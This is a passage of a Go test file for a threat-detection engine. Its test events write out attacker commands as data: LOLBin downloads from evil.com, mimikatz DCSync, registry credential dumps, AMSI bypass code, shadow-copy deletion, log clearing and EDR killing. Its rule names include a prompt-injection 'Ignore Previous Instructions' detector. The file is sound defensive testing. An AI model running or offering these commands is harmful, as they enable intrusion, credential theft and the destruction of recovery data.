package detection

import "testing"

func TestBuiltinRuleCount(t *testing.T) {
	rules := BuiltinRules()
	if len(rules) != 57 {
		t.Errorf("BuiltinRules() = %d rules, want 57", len(rules))
	}
}

func TestAIRulesPresent(t *testing.T) {
	want := map[string]bool{
		"Prompt Injection — Ignore Previous Instructions": false,
		"Prompt Injection — Base64 Payload":               false,
		"Jailbreak Persona Request":                       false,
		"System Prompt Leak in Response":                  false,
		"AI Token Burst — Possible Abuse / DoS":           false,
		"AI Tool — Cross-Tenant Invocation":               false,
		"Prompt Injection — Encoding Evasion":             false,
	}
	for _, r := range BuiltinRules() {
		if _, ok := want[r.Name]; ok {
			want[r.Name] = true
		}
	}
	for name, found := range want {
		if !found {
			t.Errorf("expected AI rule %q to be present in BuiltinRules", name)
		}
	}
}

func TestBuiltinRuleCompleteness(t *testing.T) {
	for _, r := range BuiltinRules() {
		if r.Name == "" {
			t.Error("rule has empty name")
		}
		if r.DataSource == "" {
			t.Errorf("rule %q has empty data source", r.Name)
		}
		if len(r.MitreIDs) == 0 {
			t.Errorf("rule %q has no MITRE IDs", r.Name)
		}
		if r.Severity == "" {
			t.Errorf("rule %q has no severity", r.Name)
		}
		if !r.Enabled {
			t.Errorf("rule %q is not enabled", r.Name)
		}
	}
}

func TestBuiltinRuleUniqueNames(t *testing.T) {
	seen := make(map[string]bool)
	for _, r := range BuiltinRules() {
		if seen[r.Name] {
			t.Errorf("duplicate rule name %q", r.Name)
		}
		seen[r.Name] = true
	}
}

func TestBuiltinRuleUniqueIDs(t *testing.T) {
	seen := make(map[int64]bool)
	for _, r := range BuiltinRules() {
		if seen[r.ID] {
			t.Errorf("duplicate rule ID %d for rule %q", r.ID, r.Name)
		}
		seen[r.ID] = true
	}
}

func TestBuiltinRuleDetections(t *testing.T) {
	engine := NewEngine()
	for _, rule := range BuiltinRules() {
		if err := engine.AddRule(rule); err != nil {
			t.Fatalf("AddRule(%q): %v", rule.Name, err)
		}
	}

	tests := []TestCase{
		// =====================================================================
		// Rule 17: Log Clearing (strengthened regex)
		// =====================================================================
		{
			Name:           "log clearing positive - wevtutil cl",
			RuleName:       "Log Clearing",
			Events:         []map[string]any{{"event_type": "process_create", "command": "wevtutil cl Security"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "log clearing positive - Clear-EventLog",
			RuleName:       "Log Clearing",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Clear-EventLog -LogName Security"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "log clearing positive - Remove-EventLog",
			RuleName:       "Log Clearing",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Remove-EventLog -LogName Application"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "log clearing positive - wmic nteventlog clear",
			RuleName:       "Log Clearing",
			Events:         []map[string]any{{"event_type": "process_create", "command": "wmic nteventlog where filename='Security' clear"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "log clearing negative - wevtutil query",
			RuleName:    "Log Clearing",
			Events:      []map[string]any{{"event_type": "process_create", "command": "wevtutil qe Security"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 20: AV/EDR Tamper (strengthened regex)
		// =====================================================================
		{
			Name:           "edr tamper positive - taskkill MsMpEng",
			RuleName:       "AV/EDR Tamper",
			Events:         []map[string]any{{"event_type": "process_create", "command": "taskkill /f /im MsMpEng.exe"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "edr tamper positive - net stop WinDefend",
			RuleName:       "AV/EDR Tamper",
			Events:         []map[string]any{{"event_type": "process_create", "command": "net stop WinDefend"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "edr tamper positive - Set-MpPreference disable",
			RuleName:       "AV/EDR Tamper",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Set-MpPreference -DisableRealtimeMonitoring $true"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "edr tamper positive - sc config Sense disabled",
			RuleName:       "AV/EDR Tamper",
			Events:         []map[string]any{{"event_type": "process_create", "command": "sc config Sense start= disabled"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "edr tamper positive - taskkill CrowdStrike",
			RuleName:       "AV/EDR Tamper",
			Events:         []map[string]any{{"event_type": "process_create", "command": "taskkill /f /im CrowdStrike.exe"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "edr tamper positive - net stop wazuh",
			RuleName:       "AV/EDR Tamper",
			Events:         []map[string]any{{"event_type": "process_create", "command": "net stop wazuh"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "edr tamper negative - net start WinDefend",
			RuleName:    "AV/EDR Tamper",
			Events:      []map[string]any{{"event_type": "process_create", "command": "net start WinDefend"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 21: Kerberoasting
		// =====================================================================
		{
			Name:     "kerberoasting positive",
			RuleName: "Kerberoasting",
			Events: []map[string]any{{
				"event_type":        "auth_success",
				"auth_protocol":     "kerberos",
				"ticket_encryption": "rc4",
				"service_account":   "true",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "kerberoasting negative - aes encryption",
			RuleName: "Kerberoasting",
			Events: []map[string]any{{
				"event_type":        "auth_success",
				"auth_protocol":     "kerberos",
				"ticket_encryption": "aes256",
				"service_account":   "true",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 22: Golden Ticket
		// =====================================================================
		{
			Name:     "golden ticket positive",
			RuleName: "Golden Ticket",
			Events: []map[string]any{{
				"event_type":           "auth_success",
				"auth_protocol":        "kerberos",
				"ticket_lifetime_hours": 720,
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "golden ticket negative - normal lifetime",
			RuleName: "Golden Ticket",
			Events: []map[string]any{{
				"event_type":           "auth_success",
				"auth_protocol":        "kerberos",
				"ticket_lifetime_hours": 8,
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 23: DCSync Attack
		// =====================================================================
		{
			Name:     "dcsync positive - mimikatz",
			RuleName: "DCSync Attack",
			Events: []map[string]any{{
				"event_type": "process_create",
				"command":    "mimikatz.exe privilege::debug lsadump::dcsync /user:krbtgt",
				"src_role":   "workstation",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "dcsync positive - DRSGetNCChanges",
			RuleName: "DCSync Attack",
			Events: []map[string]any{{
				"event_type": "process_create",
				"command":    "DRSGetNCChanges request from non-DC",
				"src_role":   "server",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "dcsync positive - repadmin syncall",
			RuleName: "DCSync Attack",
			Events: []map[string]any{{
				"event_type": "process_create",
				"command":    "repadmin /syncall /AdeP",
				"src_role":   "workstation",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "dcsync negative - from domain controller",
			RuleName: "DCSync Attack",
			Events: []map[string]any{{
				"event_type": "process_create",
				"command":    "DRSReplication event",
				"src_role":   "domain_controller",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 24: LSASS Memory Access
		// =====================================================================
		{
			Name:     "lsass access positive",
			RuleName: "LSASS Memory Access",
			Events: []map[string]any{{
				"event_type":     "process_create",
				"target_process": "lsass.exe",
				"access_type":    "read_memory",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "lsass access negative - write",
			RuleName: "LSASS Memory Access",
			Events: []map[string]any{{
				"event_type":     "process_create",
				"target_process": "lsass.exe",
				"access_type":    "write_memory",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 25: ASREPRoasting
		// =====================================================================
		{
			Name:     "asreproasting positive",
			RuleName: "ASREPRoasting",
			Events: []map[string]any{{
				"event_type":       "auth_success",
				"auth_protocol":    "kerberos",
				"preauth_required": "false",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "asreproasting negative - preauth required",
			RuleName: "ASREPRoasting",
			Events: []map[string]any{{
				"event_type":       "auth_success",
				"auth_protocol":    "kerberos",
				"preauth_required": "true",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 26: Credential Dump via Registry
		// =====================================================================
		{
			Name:           "reg dump positive - sam",
			RuleName:       "Credential Dump via Registry",
			Events:         []map[string]any{{"event_type": "process_create", "command": "reg save HKLM\\sam C:\\temp\\sam.hiv"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "reg dump positive - system",
			RuleName:       "Credential Dump via Registry",
			Events:         []map[string]any{{"event_type": "process_create", "command": "reg save HKLM\\system C:\\temp\\system.hiv"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "reg dump positive - security",
			RuleName:       "Credential Dump via Registry",
			Events:         []map[string]any{{"event_type": "process_create", "command": "reg save HKLM\\security C:\\temp\\security.hiv"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "reg dump negative - reg query",
			RuleName:    "Credential Dump via Registry",
			Events:      []map[string]any{{"event_type": "process_create", "command": "reg query HKLM\\SOFTWARE"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 27: Encoded PowerShell
		// =====================================================================
		{
			Name:     "encoded powershell positive - enc flag",
			RuleName: "Encoded PowerShell",
			Events: []map[string]any{{
				"event_type":   "process_create",
				"process_name": "powershell.exe",
				"command":      "powershell.exe -enc SQBFAFgAKABOAGUAdwA=",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "encoded powershell positive - encodedcommand",
			RuleName: "Encoded PowerShell",
			Events: []map[string]any{{
				"event_type":   "process_create",
				"process_name": "PowerShell.exe",
				"command":      "PowerShell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA=",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "encoded powershell negative - normal command",
			RuleName: "Encoded PowerShell",
			Events: []map[string]any{{
				"event_type":   "process_create",
				"process_name": "powershell.exe",
				"command":      "powershell.exe -Command Get-Process",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 28: LOLBin Download
		// =====================================================================
		{
			Name:           "lolbin positive - certutil urlcache",
			RuleName:       "LOLBin Download",
			Events:         []map[string]any{{"event_type": "process_create", "command": "certutil -urlcache -split -f http://evil.com/payload.exe"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "lolbin positive - regsvr32 scrobj",
			RuleName:       "LOLBin Download",
			Events:         []map[string]any{{"event_type": "process_create", "command": "regsvr32 /s /n /u /i:http://evil.com/file.sct scrobj.dll"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "lolbin positive - rundll32 javascript",
			RuleName:       "LOLBin Download",
			Events:         []map[string]any{{"event_type": "process_create", "command": "rundll32 javascript:\"..\\mshtml,RunHTMLApplication\""}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "lolbin negative - certutil hash",
			RuleName:    "LOLBin Download",
			Events:      []map[string]any{{"event_type": "process_create", "command": "certutil -hashfile C:\\file.exe SHA256"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 29: WMIC Remote Execution
		// =====================================================================
		{
			Name:           "wmic remote positive",
			RuleName:       "WMIC Remote Execution",
			Events:         []map[string]any{{"event_type": "process_create", "command": "wmic /node:192.168.1.10 process call create \"cmd.exe /c whoami\""}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "wmic remote negative - local wmic",
			RuleName:    "WMIC Remote Execution",
			Events:      []map[string]any{{"event_type": "process_create", "command": "wmic process list brief"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 30: MSHTA Script Execution
		// =====================================================================
		{
			Name:     "mshta positive - http",
			RuleName: "MSHTA Script Execution",
			Events: []map[string]any{{
				"event_type":   "process_create",
				"process_name": "mshta.exe",
				"command":      "mshta.exe http://evil.com/payload.hta",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "mshta positive - javascript",
			RuleName: "MSHTA Script Execution",
			Events: []map[string]any{{
				"event_type":   "process_create",
				"process_name": "mshta.exe",
				"command":      "mshta.exe javascript:alert(1)",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "mshta negative - different process",
			RuleName: "MSHTA Script Execution",
			Events: []map[string]any{{
				"event_type":   "process_create",
				"process_name": "notepad.exe",
				"command":      "notepad.exe http://example.com",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 31: BITSAdmin Transfer
		// =====================================================================
		{
			Name:           "bitsadmin positive",
			RuleName:       "BITSAdmin Transfer",
			Events:         []map[string]any{{"event_type": "process_create", "command": "bitsadmin /transfer myJob http://evil.com/payload.exe C:\\temp\\payload.exe"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "bitsadmin negative - list",
			RuleName:    "BITSAdmin Transfer",
			Events:      []map[string]any{{"event_type": "process_create", "command": "bitsadmin /list /verbose"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 32: Scheduled Task Creation
		// =====================================================================
		{
			Name:           "schtasks positive",
			RuleName:       "Scheduled Task Creation",
			Events:         []map[string]any{{"event_type": "process_create", "command": "schtasks /create /tn backdoor /tr C:\\malware.exe /sc ONSTART"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "schtasks positive - powershell",
			RuleName:       "Scheduled Task Creation",
			Events:         []map[string]any{{"event_type": "process_create", "command": "New-ScheduledTask -Action $action -Trigger $trigger"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "schtasks negative - query",
			RuleName:    "Scheduled Task Creation",
			Events:      []map[string]any{{"event_type": "process_create", "command": "schtasks /query /tn backup"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 33: Registry Run Key Modification
		// =====================================================================
		{
			Name:           "reg run key positive",
			RuleName:       "Registry Run Key Modification",
			Events:         []map[string]any{{"event_type": "process_create", "command": `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v malware /d C:\malware.exe`}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "reg run key positive - RunOnce",
			RuleName:       "Registry Run Key Modification",
			Events:         []map[string]any{{"event_type": "process_create", "command": `reg add HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce /v dropper /d C:\dropper.exe`}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "reg run key negative - different key",
			RuleName:    "Registry Run Key Modification",
			Events:      []map[string]any{{"event_type": "process_create", "command": `reg add HKLM\Software\SomeApp /v setting /d value`}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 34: WMI Event Subscription
		// =====================================================================
		{
			Name:           "wmi subscription positive - EventConsumer",
			RuleName:       "WMI Event Subscription",
			Events:         []map[string]any{{"event_type": "process_create", "command": "wmic /namespace:\\\\root\\subscription path __EventConsumer"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "wmi subscription positive - Register-WmiEvent",
			RuleName:       "WMI Event Subscription",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Register-WmiEvent -Query 'SELECT * FROM __InstanceCreationEvent'"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "wmi subscription positive - CommandLineEventConsumer",
			RuleName:       "WMI Event Subscription",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Set-WmiInstance -Class CommandLineEventConsumer -Arguments @{Name='backdoor'}"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "wmi subscription negative - wmic process",
			RuleName:    "WMI Event Subscription",
			Events:      []map[string]any{{"event_type": "process_create", "command": "wmic process list brief"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 35: Startup Folder Drop
		// =====================================================================
		{
			Name:           "startup folder positive",
			RuleName:       "Startup Folder Drop",
			Events:         []map[string]any{{"event_type": "file_modified", "file_path": `C:\Users\victim\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\malware.exe`}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "startup folder positive - Start Menu",
			RuleName:       "Startup Folder Drop",
			Events:         []map[string]any{{"event_type": "file_modified", "file_path": `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\evil.bat`}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "startup folder negative - desktop file",
			RuleName:    "Startup Folder Drop",
			Events:      []map[string]any{{"event_type": "file_modified", "file_path": `C:\Users\victim\Desktop\document.docx`}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 36: WinRM Lateral Movement
		// =====================================================================
		{
			Name:     "winrm positive - port 5985 from user zone",
			RuleName: "WinRM Lateral Movement",
			Events: []map[string]any{{
				"event_type": "network_connection",
				"dst_port":   "5985",
				"src_zone":   "user",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "winrm positive - port 5986",
			RuleName: "WinRM Lateral Movement",
			Events: []map[string]any{{
				"event_type": "network_connection",
				"dst_port":   "5986",
				"src_zone":   "server",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "winrm negative - from admin zone",
			RuleName: "WinRM Lateral Movement",
			Events: []map[string]any{{
				"event_type": "network_connection",
				"dst_port":   "5985",
				"src_zone":   "admin",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 37: DCOM Lateral Execution
		// =====================================================================
		{
			Name:     "dcom positive - mmc spawning powershell",
			RuleName: "DCOM Lateral Execution",
			Events: []map[string]any{{
				"event_type":     "process_create",
				"parent_process": "mmc.exe",
				"command":        "powershell.exe -Command Invoke-Expression",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "dcom positive - dllhost spawning cmd",
			RuleName: "DCOM Lateral Execution",
			Events: []map[string]any{{
				"event_type":     "process_create",
				"parent_process": "dllhost.exe",
				"command":        "cmd.exe /c whoami",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "dcom negative - explorer spawning cmd",
			RuleName: "DCOM Lateral Execution",
			Events: []map[string]any{{
				"event_type":     "process_create",
				"parent_process": "explorer.exe",
				"command":        "cmd.exe /c dir",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 38: Remote Service Creation
		// =====================================================================
		{
			Name:           "remote service positive",
			RuleName:       "Remote Service Creation",
			Events:         []map[string]any{{"event_type": "process_create", "command": `sc \\192.168.1.10 create backdoor binPath= C:\malware.exe`}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "remote service negative - local sc create",
			RuleName:    "Remote Service Creation",
			Events:      []map[string]any{{"event_type": "process_create", "command": "sc create myservice binPath= C:\\app.exe"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 39: AMSI Bypass Attempt
		// =====================================================================
		{
			Name:           "amsi bypass positive - AmsiScanBuffer",
			RuleName:       "AMSI Bypass Attempt",
			Events:         []map[string]any{{"event_type": "process_create", "command": "[Runtime.InteropServices.Marshal]::Copy($buf, 0, $ptr, 6) # patch AmsiScanBuffer"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "amsi bypass positive - amsiInitFailed",
			RuleName:       "AMSI Bypass Attempt",
			Events:         []map[string]any{{"event_type": "process_create", "command": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "amsi bypass positive - AmsiUtils",
			RuleName:       "AMSI Bypass Attempt",
			Events:         []map[string]any{{"event_type": "process_create", "command": "AmsiUtils bypass technique"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "amsi bypass negative - normal powershell",
			RuleName:    "AMSI Bypass Attempt",
			Events:      []map[string]any{{"event_type": "process_create", "command": "Get-Process | Where-Object { $_.CPU -gt 100 }"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 40: ETW Tampering
		// =====================================================================
		{
			Name:           "etw tamper positive - EtwEventWrite",
			RuleName:       "ETW Tampering",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Patch EtwEventWrite to return 0"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "etw tamper positive - logman stop",
			RuleName:       "ETW Tampering",
			Events:         []map[string]any{{"event_type": "process_create", "command": "logman stop EventLog-Security"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "etw tamper positive - Remove-EtwTraceProvider",
			RuleName:       "ETW Tampering",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Remove-EtwTraceProvider -Guid {abcd}"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "etw tamper negative - logman query",
			RuleName:    "ETW Tampering",
			Events:      []map[string]any{{"event_type": "process_create", "command": "logman query"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 41: Shadow Copy Deletion
		// =====================================================================
		{
			Name:           "shadow copy positive - vssadmin",
			RuleName:       "Shadow Copy Deletion",
			Events:         []map[string]any{{"event_type": "process_create", "command": "vssadmin delete shadows /all /quiet"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "shadow copy positive - wmic",
			RuleName:       "Shadow Copy Deletion",
			Events:         []map[string]any{{"event_type": "process_create", "command": "wmic shadowcopy delete"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "shadow copy positive - bcdedit",
			RuleName:       "Shadow Copy Deletion",
			Events:         []map[string]any{{"event_type": "process_create", "command": "bcdedit /set {default} recoveryenabled no"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "shadow copy negative - vssadmin list",
			RuleName:    "Shadow Copy Deletion",
			Events:      []map[string]any{{"event_type": "process_create", "command": "vssadmin list shadows"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 42: Disable Windows Firewall
		// =====================================================================
		{
			Name:           "firewall disable positive - netsh",
			RuleName:       "Disable Windows Firewall",
			Events:         []map[string]any{{"event_type": "process_create", "command": "netsh advfirewall set allprofiles state off"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "firewall disable positive - powershell",
			RuleName:       "Disable Windows Firewall",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "firewall disable negative - netsh show",
			RuleName:    "Disable Windows Firewall",
			Events:      []map[string]any{{"event_type": "process_create", "command": "netsh advfirewall show allprofiles"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 43: DLL Side-Loading Indicator
		// =====================================================================
		{
			Name:     "dll sideload positive",
			RuleName: "DLL Side-Loading Indicator",
			Events: []map[string]any{{
				"event_type":    "process_create",
				"unsigned_dll":  "true",
				"dll_load_path": "C:\\Users\\Public\\Downloads",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "dll sideload negative - system32 path",
			RuleName: "DLL Side-Loading Indicator",
			Events: []map[string]any{{
				"event_type":    "process_create",
				"unsigned_dll":  "true",
				"dll_load_path": "system32",
			}},
			ShouldMatch: false,
		},
		{
			Name:     "dll sideload negative - signed dll",
			RuleName: "DLL Side-Loading Indicator",
			Events: []map[string]any{{
				"event_type":    "process_create",
				"unsigned_dll":  "false",
				"dll_load_path": "C:\\temp",
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 44: USN Journal Deletion
		// =====================================================================
		{
			Name:           "usn journal positive",
			RuleName:       "USN Journal Deletion",
			Events:         []map[string]any{{"event_type": "process_create", "command": "fsutil usn deletejournal /D C:"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "usn journal negative - query",
			RuleName:    "USN Journal Deletion",
			Events:      []map[string]any{{"event_type": "process_create", "command": "fsutil usn queryjournal C:"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 45: Network Share Enumeration
		// =====================================================================
		{
			Name:           "net share enum positive - net view",
			RuleName:       "Network Share Enumeration",
			Events:         []map[string]any{{"event_type": "process_create", "command": "net view \\\\fileserver"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "net share enum positive - Get-SmbShare",
			RuleName:       "Network Share Enumeration",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Get-SmbShare -CimSession dc01"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "net share enum positive - net share",
			RuleName:       "Network Share Enumeration",
			Events:         []map[string]any{{"event_type": "process_create", "command": "net share"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "net share enum negative - net use",
			RuleName:    "Network Share Enumeration",
			Events:      []map[string]any{{"event_type": "process_create", "command": "net use Z: \\\\server\\share"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 46: Domain Trust Discovery
		// =====================================================================
		{
			Name:           "domain trust positive - nltest",
			RuleName:       "Domain Trust Discovery",
			Events:         []map[string]any{{"event_type": "process_create", "command": "nltest /domain_trusts /all_trusts"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "domain trust positive - Get-ADTrust",
			RuleName:       "Domain Trust Discovery",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Get-ADTrust -Filter *"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "domain trust positive - dsquery trust",
			RuleName:       "Domain Trust Discovery",
			Events:         []map[string]any{{"event_type": "process_create", "command": "dsquery trust -domain corp.local"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "domain trust positive - Get-ForestTrust",
			RuleName:       "Domain Trust Discovery",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Get-ForestTrust"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "domain trust negative - nltest dclist",
			RuleName:    "Domain Trust Discovery",
			Events:      []map[string]any{{"event_type": "process_create", "command": "nltest /dclist:corp.local"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 47: Bulk Account Enumeration
		// =====================================================================
		{
			Name:           "account enum positive - net user domain",
			RuleName:       "Bulk Account Enumeration",
			Events:         []map[string]any{{"event_type": "process_create", "command": "net user /domain"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "account enum positive - Get-ADUser",
			RuleName:       "Bulk Account Enumeration",
			Events:         []map[string]any{{"event_type": "process_create", "command": "Get-ADUser -Filter * -Properties *"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "account enum positive - dsquery user",
			RuleName:       "Bulk Account Enumeration",
			Events:         []map[string]any{{"event_type": "process_create", "command": "dsquery user -limit 0"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:           "account enum positive - net group domain",
			RuleName:       "Bulk Account Enumeration",
			Events:         []map[string]any{{"event_type": "process_create", "command": "net group /domain"}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:        "account enum negative - net user local",
			RuleName:    "Bulk Account Enumeration",
			Events:      []map[string]any{{"event_type": "process_create", "command": "net user admin"}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 48: DNS TXT Record Exfiltration
		// =====================================================================
		{
			Name:     "dns txt exfil positive",
			RuleName: "DNS TXT Record Exfiltration",
			Events: []map[string]any{{
				"event_type":   "dns_query",
				"query_type":   "TXT",
				"query_length": 150,
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "dns txt exfil negative - short query",
			RuleName: "DNS TXT Record Exfiltration",
			Events: []map[string]any{{
				"event_type":   "dns_query",
				"query_type":   "TXT",
				"query_length": 20,
			}},
			ShouldMatch: false,
		},
		{
			Name:     "dns txt exfil negative - A record",
			RuleName: "DNS TXT Record Exfiltration",
			Events: []map[string]any{{
				"event_type":   "dns_query",
				"query_type":   "A",
				"query_length": 150,
			}},
			ShouldMatch: false,
		},

		// =====================================================================
		// Rule 49: C2 Beacon Pattern
		// =====================================================================
		{
			Name:     "c2 beacon positive",
			RuleName: "C2 Beacon Pattern",
			Events: []map[string]any{{
				"event_type":                "network_connection",
				"connection_interval_stddev": 2.0,
				"connection_count":           100,
				"dst_port":                  "443",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "c2 beacon positive - port 8080",
			RuleName: "C2 Beacon Pattern",
			Events: []map[string]any{{
				"event_type":                "network_connection",
				"connection_interval_stddev": 1.5,
				"connection_count":           200,
				"dst_port":                  "8080",
			}},
			ShouldMatch:    true,
			ExpectedAlerts: 1,
		},
		{
			Name:     "c2 beacon negative - high stddev",
			RuleName: "C2 Beacon Pattern",
			Events: []map[string]any{{
				"event_type":                "network_connection",
				"connection_interval_stddev": 30.0,
				"connection_count":           100,
				"dst_port":                  "443",
			}},
			ShouldMatch: false,
		},
		{
			Name:     "c2 beacon negative - low count",
			RuleName: "C2 Beacon Pattern",
			Events: []map[string]any{{
				"event_type":                "network_connection",
				"connection_interval_stddev": 2.0,
				"connection_count":           10,
				"dst_port":                  "443",
